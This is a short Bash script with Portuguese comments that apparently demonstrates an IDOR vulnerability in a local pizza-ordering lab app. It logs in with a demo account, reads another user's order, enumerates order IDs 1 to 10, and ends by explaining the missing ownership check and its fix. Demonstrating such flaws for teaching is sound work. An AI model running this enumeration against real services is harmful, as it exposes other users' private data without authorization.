#!/usr/bin/env bash
# Demonstração de IDOR (Insecure Direct Object Reference) — OWASP A01
# Vulnerabilidade V2: GET /pedidos/{id} não verifica se o pedido pertence ao usuário autenticado
set -euo pipefail

BASE_URL="http://localhost:8001"

sep() { echo -e "\n\033[1;33m─── $* ───\033[0m\n"; }

sep "1. Login como joao.silva (user_id = 2)"
RESPONSE=$(curl -s -X POST "$BASE_URL/auth/login" \
  -H "Content-Type: application/json" \
  -d '{"username": "joao.silva", "password": "pizza123"}')

echo "$RESPONSE" | python3 -m json.tool

TOKEN=$(echo "$RESPONSE" | python3 -c "import sys,json; print(json.load(sys.stdin)['token'])")
echo "Token obtido: ${TOKEN:0:40}..."

sep "2. Acessando pedido 1 (pertence a joao.silva — legítimo)"
curl -s "$BASE_URL/pedidos/1" \
  -H "Authorization: Bearer $TOKEN" | python3 -m json.tool

sep "3. IDOR: acessando pedido 3 (pertence a maria.souza — user_id=3)"
echo "joao.silva (user_id=2) acessa pedido de maria.souza sem restrição alguma:"
curl -s "$BASE_URL/pedidos/3" \
  -H "Authorization: Bearer $TOKEN" | python3 -m json.tool

sep "4. IDOR: varrendo pedidos de 1 a 10 com o token de joao.silva"
echo "Enumerando todos os pedidos da aplicação..."
for id in $(seq 1 10); do
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" \
    "$BASE_URL/pedidos/$id" -H "Authorization: Bearer $TOKEN")
  if [ "$STATUS" = "200" ]; then
    DATA=$(curl -s "$BASE_URL/pedidos/$id" -H "Authorization: Bearer $TOKEN")
    USER_ID=$(echo "$DATA" | python3 -c "import sys,json; print(json.load(sys.stdin)['user_id'])")
    PIZZA=$(echo "$DATA" | python3 -c "import sys,json; print(json.load(sys.stdin)['pizza'])")
    echo "  Pedido $id → user_id=$USER_ID | pizza=$PIZZA"
  fi
done

sep "Resultado"
echo "Um usuário comum consegue ver pedidos de todos os outros usuários."
echo "Causa:    o endpoint busca o pedido pelo ID sem checar se pertence ao usuário do token."
echo "Correção: verificar pedido.user_id == claims['sub'] antes de retornar os dados."
